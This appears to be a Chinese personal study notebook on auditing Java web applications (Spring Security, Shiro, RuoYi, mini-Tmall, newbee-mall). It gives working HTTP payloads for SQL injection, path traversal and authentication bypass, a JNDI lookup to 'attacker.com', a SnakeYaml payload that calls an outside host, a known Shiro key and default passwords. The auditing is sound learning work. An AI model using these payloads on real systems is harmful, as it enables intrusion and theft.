假设我们有一个订单管理系统，其中有一个服务类OrderService，用于处理订单相关的业务逻辑。
@Service
public class OrderService {

    @PreAuthorize("hasAuthority('modify_order')")
    public void updateOrder(Order order) {
        // 更新订单的逻辑
    }
}

在这个例子中，只有具有'modify_order'权限的用户才能调用updateOrder方法来更新订单。如果一个没有该权限的用户尝试调用这个方法，Spring Security 会阻止该方法的执行，并抛出一个访问被拒绝的异常。
四、与其他 Spring Security 功能的配合
与用户认证机制配合
在用户登录时，Spring Security 会对用户进行身份验证，并根据用户的角色、权限等信息创建Authentication对象。这个对象在后续的权限检查中被使用。
与配置文件配合
可以通过配置文件（如application.properties或application.yml）来配置权限相关的信息，例如定义不同用户角色所具有的权限。
例如，可以配置一个用户角色为admin的用户具有'modify_order'权限。
总之，@PreAuthorize注解提供了一种方便的方法来在方法级别进行细粒度的权限控制，确保只有具有适当权限的用户才能执行特定的方法。
```



后面学习了一下这篇文章觉得写的很好

[Spring Security（新版本）实现权限认证	与授权_spring security 请求参数 principal-CSDN博客](https://blog.csdn.net/weixin_46073538/article/details/128641746)



```c++
看了这篇文章，总结一下自己理解，原有spring security提供了一套完整的认证授权模板，我们只需要根据实际业务逻辑重写实现方法或者继承其中的类就可以使用
    
    首先在spring security的配置文件中定义了需要认证授权的路由，和其他可以匿名访问的路由。
    
    用户访问登录路由，输入账户密码，将输入内容封装到Authorization 对象当中，其后 UserDetialsService类中的loadUserByUsername根据传入Authorization 对象的用户名密码参数进行查找对象的操作,返回一个Authentication对象，Authentication对象存储了用户信息以及权限信息，并将此对象放置在了spring security的上下文之中，之后在同一个请求线程之中调用，至此认证完毕，进一步访问接口的时候，通过@PreAuthorize("hasAuthority('bnt.sysRole.list')")注解，spring security就会访问上下文中的Authentication对象的权限信息进行鉴权判断，至此授权结束。


所以实际审计的时候，只需要关注对于具体方法的重写
    UserDetialsService、UserDetails、PasswordEncoder类
    loadUserByUsername方法
    
    之后就是去看security 的配置文件对于路由是怎么定义的，一般来说会开放一部分路由，其他全部需要鉴权认证。
    
    看这篇文章这里也算是初步搞懂了spring security在干什么了
```





#### RBAC权限管理系统



![image-20241218103842227](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241218103842227.png?imageMogr2/format/webp)



swagger 

actuator

druid

```c++
GET /\..\..\..\..\..\..\..\..\..\..\..\..\etc\passwd HTTP/1.1
    
    GET /act@#$%!uator HTTP/1.1
    GET /act	uator HTTP/1.1
    
    如下payload路由可爆tomcat版本信息和一些包名
    
```

弱口令，可以爆破啥的就不说了。



他这里挖了个后端的self-xss 我觉得意义不大，跳过



第一处sql注入



```c++
GET /api/user?page=1&limit=10&userName=&nickName=(SELECT+1+FROM+(SELECT(if(1,sleep(3),1)))a) HTTP/1.1
Host: 127.0.0.1:8088
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0
Accept: application/json, text/javascript, */*; q=0.01
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Accept-Encoding: gzip, deflate
X-Requested-With: XMLHttpRequest
Connection: close
Referer: http://127.0.0.1:8088/api/user/index
Cookie: JSESSIONID=D0B8573C5986191CD73952FAB929C473; remember-me=YWRtaW46MTczNTY5OTg0MDI5ODpmMTkzYjk4NGEwYzUxN2EyYTUzOTAxOThhN2YzZDM5Ng
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Priority: u=0


```



没想到这里nickname 是int型的注入。。真奇怪蛤

![image-20241218153842965](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241218153842965.png?imageMogr2/format/webp)



这里的u是把表名起了别名 原来语句支持



select my_user.user_id from my_user 的查询



```
<select id="getFuzzyUserByPage" resultType="com.codermy.myspringsecurityplus.admin.entity.MyUser">
    SELECT u.user_id,u.dept_id,u.user_name,u.password,u.nick_name,u.phone,u.email,u.status,u.create_time,u.update_time
    FROM my_user u
    left join my_dept d on u.dept_id = d.dept_id
    <where>
        <if test="nickName != null and nickName != ''">
            AND u.nick_name like CONCAT('%', ${nickName}, '%')
        </if>
        <if test="userName != null and userName != ''">
            AND u.user_name like CONCAT('%', ${userName}, '%')
        </if>
        <if test="deptId != null and deptId != ''">
            AND (u.dept_id = #{deptId} OR u.dept_id IN ( SELECT e.dept_id FROM my_dept e WHERE FIND_IN_SET(#{deptId},ancestors) ))
        </if>
        <!-- 数据范围过滤 -->
        ${params.dataScope}
    </where>
    ORDER BY u.user_id
</select>
```



最终我也定位到了漏洞产生点



执行的sql语句



```c++
 SELECT u.user_id,u.dept_id,u.user_name,u.password,u.nick_name,u.phone,u.email,u.status,u.create_time,u.update_time
        FROM my_user u where u.nick_name like CONCAT('%', sleep(1), '%') LIMIT 1
```



等于这里用了 $（）直接拼接，我们输入任何语句都会被拼接进去



也可以看到 limit offset参数并未走到最终的sql语句，不用考虑这边的sqli



而且，这里传递是对象类型进入controller，也就表名其实我们注入的时候可以去尝试返回包别的用户类型的字段值去尝试注入，最终还是要有用户类型的值拼接到sql语句当中



dependency-check



maven添加



```c++
  <plugin>
                <groupId>org.owasp</groupId>
                <artifactId>dependency-check-maven</artifactId>
                <version>5.2.4</version>
                <configuration>
                    <autoUpdate>true</autoUpdate>
                </configuration>
                <executions>
                    <execution>
                        <goals>
                            <goal>check</goal>
                        </goals>
                    </execution>
                </executions>
            </plugin>
```

![image-20241218161812021](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241218161812021.png?imageMogr2/format/webp)



之后执行这个check检测



![image-20241218162314717](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241218162314717.png?imageMogr2/format/webp)



之后给出存在漏洞的依赖



![image-20241218161830545](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241218161830545.png?imageMogr2/format/webp)

这套系统使用了spring security ,我们重点来看接口认证鉴权是怎么做的。





![image-20241223194002142](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241223194002142.png?imageMogr2/format/webp)



在spring security 中找到注解为

```c++
@EnableWebSecurity
@EnableGlobalMethodSecurity(prePostEnabled = true)  // prePostEnabled = true 开启认证机制
    
    的文件
```

看到UserDetailsServiceImpl

类实现了



```
loadUserByUsername
```

![image-20241223194055001](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241223194055001.png?imageMogr2/format/webp)



![image-20241223194238745](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241223194238745.png?imageMogr2/format/webp)



跟进



![image-20241223194248040](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241223194248040.png?imageMogr2/format/webp)

使用select注解将sql返回结果映射为对象



访问接口的认证机制我看了下，应该用的是原生的 security处理的





#### 办公OA管理系统





![image-20241223204236331](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241223204236331.png?imageMogr2/format/webp)

resources 的static目录下静态文件可以通过正常/路由访问



该项目的鉴权代码



![image-20241223205643726](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241223205643726.png?imageMogr2/format/webp)



拦截器代码，具体鉴权逻辑代码



![image-20241223205700790](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241223205700790.png?imageMogr2/format/webp)



![image-20241223213121971](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241223213121971.png?imageMogr2/format/webp)



这套系统用了个JPA查询机制，不太想学这个了，跳了





#### 迷你天猫商城系统

![image-20241224145425053](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241224145425053.png?imageMogr2/format/webp)

前台搜索就是注入，估计安全性做的一拖，看看能不能打出什么有意思的漏洞



走一遍用户注册登录流程，顺便看看代码



![image-20241224150833373](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241224150833373.png?imageMogr2/format/webp)

![image-20241224151300084](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241224151300084.png?imageMogr2/format/webp)



```c++
简单参数以及有时候对象会接收，其余不会
```





##### 组件漏洞

###### log4j2



在log4j2的2.0-beta9 到 2.15.0（不包括安全版本 2.12.2、2.12.3 和 2.3.1）版本内存在着JNDI注入的CVE-2021-44228



这套系统用了log4j2组件，顺手学习一下

```c++
https://blog.csdn.net/weixin_32265569/article/details/110723441	
```



###### fastjson 小于1.2.83存在漏洞等等，需要验证漏洞版本



```c++
https://xz.aliyun.com/t/16547?time__1311=GuD%3DY5BK0I8x%2FD0lD2mDuDfozxRQAiSAfeD#toc-0
```

[分享Fastjson反序列化漏洞原理+漏洞复现+实战案例+POC收集 - 先知社区](https://xz.aliyun.com/t/16886?time__1311=Gui%3DGK0KeGxBMx%2BxCq7I4iI7E4Rh1QYoD#toc-5)



```c++
ctx.lookup("ldap://attacker.com:1099/Evil") //漏洞产生代码
    实例化Evil对象，Evil对象的构造函数等方法含有恶意代码即可产生rce漏洞
```

```c++
java ldap服务生成 https://github.com/Java-Chains/web-chains/

```

这里的jmrp没太看懂，后面再看看

[Java中Fastjson各版本漏洞对抗史与总结 - 先知社区](https://xz.aliyun.com/t/14872?time__1311=GqA2Y50K4IxBqDwqeqBKKAKAUt2Tq3x#toc-14)



这个lookup还有fastjson的漏洞产生原理有空记得学下

[Java安全：基础漏洞审计实战 - 先知社区](https://xz.aliyun.com/t/16351?time__1311=GuD%3D0KAIeGxRx05q4%2BxCq7IF%2BR3t5df3x)

[从JNDI到log4j2漏洞 - 先知社区](https://xz.aliyun.com/t/15880?time__1311=GqjxnDgQiQi%3DdGNDQ0PBK0Q%3DgwXDRlOWoD#toc-3)



这里我看pom.xml依赖版本不存在漏洞，但是不知道为啥这里还是能用url探测。。。



```c++
POST /tmall/admin/product HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Accept-Encoding: gzip, deflate, br
Connection: keep-alive
Cookie: username=admin; JSESSIONID=E750236E2A07615D24346E963D5B7586
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: none
Sec-Fetch-User: ?1
Priority: u=0, i
Content-Type: application/x-www-form-urlencoded
Content-Length: 216

product_category_id=1&product_isEnabled=0&product_name=123&product_price=99&product_sale_price=1&propertyJson={"@type":"java.net.Inet4Address","val":"70c5071f.log.dnslog.sbs"}&productDetailslmageList=&product_title=1
```

好像这里1.2.83只支持dnslog的利用







![image-20241224170650461](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241224170650461.png?imageMogr2/format/webp)

有点抽象，上传jsp直接解析了

![image-20241224171806424](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241224171806424.png?imageMogr2/format/webp)



后台鉴权使用



```c++
getRequestURI()
```

函数导致鉴权绕过



poc

```c++
GET /admin/login/../../tmall/admin/order HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Accept-Encoding: gzip, deflate, br
Connection: keep-alive
Cookie: 
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: none
Sec-Fetch-User: ?1
Priority: u=0, i


```

![image-20241224171837936](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241224171837936.png?imageMogr2/format/webp)



这里有一点需要注意，

```c++
GET /tmall/admin/login/../order HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Accept-Encoding: gzip, deflate, br
Connection: keep-alive
Cookie: 
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: none
Sec-Fetch-User: ?1
Priority: u=0, i


```

这种绕过是不行的，spring会找不到对应的路由，只能采用上面那种方式，其实上面那种方式是在tomcat层面进行路由的穿越

然后后台估计又有上传rce。。。



这套系统过了，感觉给的这几个案例，系统都不是很好，不大型。



##### other

![image-20241224153951605](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241224153951605.png?imageMogr2/format/webp)

这种传入参数值为int的可以不用去考虑sql注入了，基本上我看mapper一搜索，没有${}其实也不用关注sql注入了，其余都有预编译，这里就order by 没做预编译



这里考虑一下数字溢出的问题



https://mysql.net.cn/doc/refman/8.0/en/out-of-range-and-overflow.html



```c++
这篇写的很清除，不过似乎默认mysql是严格模式，很难出现利用数据溢出达到挖洞的这种效果	
```



![image-20241224152159800](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241224152159800.png?imageMogr2/format/webp)



验证用户名是否重复，跟进最后sql语句





![image-20241224152231385](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241224152231385.png?imageMogr2/format/webp)



均采用预编译处理





#### 进销存(货物)管理系统

https://www.javasec.org/



这套系统使用了shiro，顺手学习shiro。。。。

##### shiro

[最全Shiro教程，一篇学会Shiro权限管理-CSDN博客](https://blog.csdn.net/qq_45299673/article/details/122091352)

这篇很好

![image-20241226155059394](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241226155059394.png?imageMogr2/format/webp)



![image-20241226160122416](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241226160122416.png?imageMogr2/format/webp)



一般来说，shiro的认证代码在这里

![image-20241226161305667](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241226161305667.png?imageMogr2/format/webp)

```c++
/**
 * 1.创建一个类继承AuthorizingRealm类（实现了Realm接口类）
 * 2.重写doGetAuthorizationInfo和doGetAuthenticationInfo方法
 * 3.重写getName方法返回当前realm的自定义名称
 */
public class MyRealm extends AuthorizingRealm {

    @Resource
    private UserDao userDao;
    @Resource
    private RoleDao roleDao;
    @Resource
    private PermissionDao permissionDao;

    @Override
    public String getName() {
        return "myRealm";
    }

    /**
     * 获取授权数据(角色权限信息)
     * @param principalCollection
     * @return
     */
    @Override
    protected AuthorizationInfo doGetAuthorizationInfo(PrincipalCollection principalCollection) {
        //获取用户的用户名
        String username  = (String) principalCollection.iterator().next();
        //根据用户名查询用户角色
        Set<String> roles = roleDao.getRoleNamesByUsername(username);
        //根据用户名查询用户权限
        Set<String> permissions = permissionDao.getPermissionByUsername(username);
        SimpleAuthorizationInfo info=new SimpleAuthorizationInfo();
        info.setRoles(roles);
        info.setStringPermissions(permissions);
        return info;
    }

    /**
     * 获取认证的安全数据（从数据库查询到的用户正确数据）
     * @param authenticationToken
     * @return
     * @throws AuthenticationException
     */
    @Override
    protected AuthenticationInfo doGetAuthenticationInfo(AuthenticationToken authenticationToken) throws AuthenticationException {
        //参数authenticationToken就是传递的 subject.login(token)
        UsernamePasswordToken token= (UsernamePasswordToken) authenticationToken;
        //从token中获取用户名
        String username = token.getUsername();
        //根据用户名从数据库查询用户安全数据
        User user = userDao.getUserByUsername(username);
        AuthenticationInfo info=new SimpleAuthenticationInfo(username,user.getPassword(),getName());
        return info;
    }
}

```

shiro的配置访问文件

```c++
@Configuration
public class ShiroConfig {
    //Shiro的方言
    @Bean
    public ShiroDialect getShiroDialect(){
        return new ShiroDialect();
    }
    //自定义Realm
    @Bean
    public MyRealm getMyRealm(){
        MyRealm myRealm=new MyRealm();
        return myRealm;
    }
    //SecurityManager安全管理器
    @Bean
    public DefaultWebSecurityManager getDefaultWebSecurityManager(MyRealm myRealm){
        DefaultWebSecurityManager securityManager=new DefaultWebSecurityManager();
        //securityManager要完成校验，需要realm
        securityManager.setRealm(myRealm);
        return securityManager;
    }
    //过滤器
    @Bean
    public ShiroFilterFactoryBean getShiroFilterFactoryBean(DefaultWebSecurityManager defaultWebSecurityManager){
        ShiroFilterFactoryBean filter=new ShiroFilterFactoryBean();
        filter.setSecurityManager(defaultWebSecurityManager);
        //设置shiro的拦截规则
        //anon 匿名用户可访问   authc  认证用户可访问
        //user 使用RemeberMe的用户可访问  perms  对应权限可访问
        //role  对应的角色可访问
        Map<String,String> filterMap=new HashMap<>();
        filterMap.put("/","anon");
        filterMap.put("/login.html","anon");
        filterMap.put("/register.html","anon");
        filterMap.put("/user/login","anon");
        filterMap.put("/user/register","anon");
        filterMap.put("/static/**","anon");
        filterMap.put("/**","authc");
        filter.setFilterChainDefinitionMap(filterMap);

        filter.setLoginUrl("/login.html");
        //设置未授权页面跳转到登录页面
        filter.setUnauthorizedUrl("/login.html");
        return filter;
    }
}

```

```c++
总结，shiro其实和spirng security大差不差
    首先观察shiro的全局配置文件对路由进行设置
    用户查询的过程还是交给UserServiceImpl 去查询
    
```

-----



本套程序的shiro配置

![image-20241226162640267](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241226162640267.png?imageMogr2/format/webp)

 MyRealm实现了认证和授权的代码



![image-20241226162835851](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241226162851470.png?imageMogr2/format/webp)

##### 组件漏洞



shiro版本为1.40



![image-20241226163016730](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241226163016730.png?imageMogr2/format/webp)





[Shiro(全系漏洞分析-截至20230331) - FreeBuf网络安全行业门户](https://www.freebuf.com/vuls/362341.html)



学习到了分号截取原理

![image-20241226163350592](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241226163350592.png?imageMogr2/format/webp)



![image-20241226170137868](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241226170137868.png?imageMogr2/format/webp)



![image-20241226170128611](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241226170128611.png?imageMogr2/format/webp)

太多了，看不完了先放放，后面看



```c++
实际上用户输入的密码与数据库密码是否相同这一比对还是在shiro框架中完成的，我们重点只需要观察Realm和配置文件，以及一些权限的绕过即可。
```



[Padding Oracle Attack(填充提示攻击)详解及验证 - 简书](https://www.jianshu.com/p/833582b2f560)

还有一个这个漏洞，感觉有点麻烦难利用，后面看下



看了一下mybatis全使用了#{ sql就不用测了



这个系统我看了下，基本就是数据库操作增删改查，没有其他功能点，很难打了

#### 若依管理系统

[RuoYi历史漏洞 | 高木のBlog](https://blog.takake.com/posts/7219/)



##### 组件漏洞

![image-20241226182244181](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241226182244181.png?imageMogr2/format/webp)



![image-20241226201422510](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241226201422510.png?imageMogr2/format/webp)



###### shiro

```c++
这里的意思就说，如果是 /*

那么
/index/ 
/index/1234/123asd/xxx
就不会被拦截

```

![image-20241227105627476](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227105627476.png?imageMogr2/format/webp)

```c++
找密钥关键字
    setCipherKey
```

![image-20241227105826980](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227105826980.png?imageMogr2/format/webp)

![image-20241227105847485](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227105847485.png?imageMogr2/format/webp)



```c++
fCq+/xW488hMTCD+cmJ3aQ==
```

md复现这个漏洞的时候，我发现我本地windows环境不可以，只能在linux环境下进行复现。。。。



![image-20241227132536684](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227132536684.png?imageMogr2/format/webp)

服了。。。。，windows环境下不知道为啥不能检测到密钥



![image-20241227132700497](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227132700497.png?imageMogr2/format/webp)



服啦。。。。

注意这里要配好数据库，注意vmware里面连接数据库的ip地址，该ip网段要是vmware与本机的网段，并且mysql添加允许外部连接访问的用户

```c++
登录MySQL数据库服务器，通过命令行输入mysql -u root -p（假设root是有管理权限的用户），然后输入密码。
创建用户（如果还没创建），使用语句CREATE USER 'new_user'@'%' IDENTIFIED BY 'user_password';，这里new_user是你要创建的用户名，user_password是用户密码，@'%'表示这个用户可以从任何IP地址连接。
授予所有数据库的所有权限，通过GRANT ALL PRIVILEGES ON *.* TO 'new_user'@'%';语句，*.*表示所有数据库和所有表。
```

###### Fastjson 1.2.60

```c++
parse 
    
parseObject
```

![image-20241226203713597](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241226203713597.png?imageMogr2/format/webp)



看了一下文章，似乎这里无法利用



这里语法不是很理解

###### SnakeYaml



![image-20241226203820895](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241226203820895.png?imageMogr2/format/webp)

![image-20241226203916464](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241226203916464.png?imageMogr2/format/webp)





###### Thymeleaf



![image-20241226204027199](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241226204027199.png?imageMogr2/format/webp)



![image-20241226204036829](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241226204036829.png?imageMogr2/format/webp)



![image-20241226204042435](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241226204042435.png?imageMogr2/format/webp)

![image-20241226204215268](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241226204215268.png?imageMogr2/format/webp)



[Thymeleaf Fragment 注入漏洞复现及新姿势扩展 - 先知社区](https://xz.aliyun.com/t/9826#toc-0)



看了下都是出现在return位置的问题，这块很晕先放放。



##### sqli



![image-20241227104100140](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227104100140.png?imageMogr2/format/webp)

![image-20241227104110770](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227104110770.png?imageMogr2/format/webp)



![image-20241227104047489](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227104047489.png?imageMogr2/format/webp)

字符型注入



```c++
POST /system/user/list HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0
Accept: application/json, text/javascript, */*; q=0.01
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Accept-Encoding: gzip, deflate, br
Content-Type: application/x-www-form-urlencoded
X-Requested-With: XMLHttpRequest
Content-Length: 171
Origin: http://127.0.0.1:8081
Connection: keep-alive
Referer: http://127.0.0.1:8081/system/user
Cookie: JSESSIONID=af093fdf-adf0-46c8-baac-6031b0e161fa
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin

pageSize=10&pageNum=1&orderByColumn=createTime&isAsc=desc&deptId=&parentId=&loginName=&phonenumber=&status=&params%5BbeginTime%5D=&params%5BendTime%5D=&params[dataScope]='
```

![image-20241227104238877](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227104238877.png?imageMogr2/format/webp)



同样别处的接口，都用了params[dataScope]=' 参数产生注入



##### 任意文件下载

```c++
String localPath = Global.getProfile();
        // 数据库资源地址
        String downloadPath = localPath + StringUtils.substringAfter(resource, Constants.RESOURCE_PREFIX);
        // 下载名称
        String downloadName = StringUtils.substringAfterLast(downloadPath, "/");
        response.setCharacterEncoding("utf-8");
        response.setContentType("multipart/form-data");
        response.setHeader("Content-Disposition",
                "attachment;fileName=" + FileUtils.setFileDownloadHeader(request, downloadName));
        FileUtils.writeBytes(downloadPath, response.getOutputStream());
```

注意代码

```c++
   String downloadPath = localPath + StringUtils.substringAfter(resource, Constants.RESOURCE_PREFIX);
Constants.RESOURCE_PREFIX 为/profile，下载的文件名要以/profile开头，之后进行路径穿越,p
```

poc



```c++
GET /common/download/resource?resource=/profile/../../1.txt HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0
Accept: application/json, text/javascript, */*; q=0.01
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Accept-Encoding: gzip, deflate, br
X-Requested-With: XMLHttpRequest
Origin: http://127.0.0.1:8081
Connection: keep-alive
Referer: http://127.0.0.1:8081/system/role
Cookie: JSESSIONID=af093fdf-adf0-46c8-baac-6031b0e161fa
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin


```

获取D:/1.txt 内容

![image-20241227105326087](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227105326087.png?imageMogr2/format/webp)

##### 定时任务

```c++
org.yaml.snakeyaml.Yaml.load('!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["ftp://5c4b349c.log.dnslog.sbs"]]]]')
```

![image-20241227151701565](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227151701565.png?imageMogr2/format/webp)

不知道这里为啥我的kali环境一直打不通，先放放，其实步骤就是哪些步骤，哎。。。。



![image-20241227164023076](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227164023076.png?imageMogr2/format/webp)

##### other

```c++
默认用户名密码
    admin admin123
    ry admin123
```





#### 企业级通用报表平台

这套不知道为啥代码跑不起来，直接看他的文档吧。。

#### 新蜂商城系统

##### sqli

![image-20241227184647264](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227184647264.png?imageMogr2/format/webp)



![image-20241227184656441](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227184656441.png?imageMogr2/format/webp)

pageUtil的goodsName属性 这里注意下pageUtil是Map<String, Object>,这里的goodsName就是String属性

![image-20241227184842147](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227184842147.png?imageMogr2/format/webp)



poc

```c++
GET /admin/goods/list?_search=false&nd=1735296562489&limit=20&page=1&sidx=&order=asc&goodsName='%7C%7C(extractvalue(1,concat(0x7e,(select+user()),0x7e)))%7C%7C' HTTP/1.1
Host: 127.0.0.1:28089
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0
Accept: application/json, text/javascript, */*; q=0.01
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Accept-Encoding: gzip, deflate, br
X-Requested-With: XMLHttpRequest
Connection: keep-alive
Referer: http://127.0.0.1:28089/admin/goods
Cookie: JSESSIONID=43D0972D3958C9C88D461964150DCD29
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin


```

![image-20241227185044987](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227185044987.png?imageMogr2/format/webp)



第二处



![image-20241227185908144](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227185908144.png?imageMogr2/format/webp)



后面设计自动化payload还是基于这种

```c++
1'
```

下面这种有时候不报错不知道为啥

```c++
'
```

poc

```c++
GET /search?keyword='%7C%7C(extractvalue(1,concat(0x7e,(select+user()),0x7e)))%7C%7C' HTTP/1.1
Host: 127.0.0.1:28089
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0
Accept: application/json, text/javascript, */*; q=0.01
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Accept-Encoding: gzip, deflate, br
X-Requested-With: XMLHttpRequest
Connection: keep-alive
Referer: http://127.0.0.1:28089/admin/goods
Cookie: JSESSIONID=43D0972D3958C9C88D461964150DCD29
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin


```

![image-20241227190027473](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227190027473.png?imageMogr2/format/webp)



##### 权限绕过

![image-20241227190245085](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227190245085.png?imageMogr2/format/webp)



未使用标准化url处理路由，request.getRequestURI();存在漏洞

```c++
/123/../admin 即可绕过鉴权处理
```

![image-20241227190355075](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227190355075.png?imageMogr2/format/webp)



![image-20241227190417501](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227190417501.png?imageMogr2/format/webp)



![image-20241227190432323](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241227190432323.png?imageMogr2/format/webp)



```c++
实际上代码处理的时候，还是对个别路由放行，对/** 拦截，这样出问题的概率会少很多
```

[过滤器设计缺陷导致权限绕过-SecIN](https://www.sec-in.com/article/26)

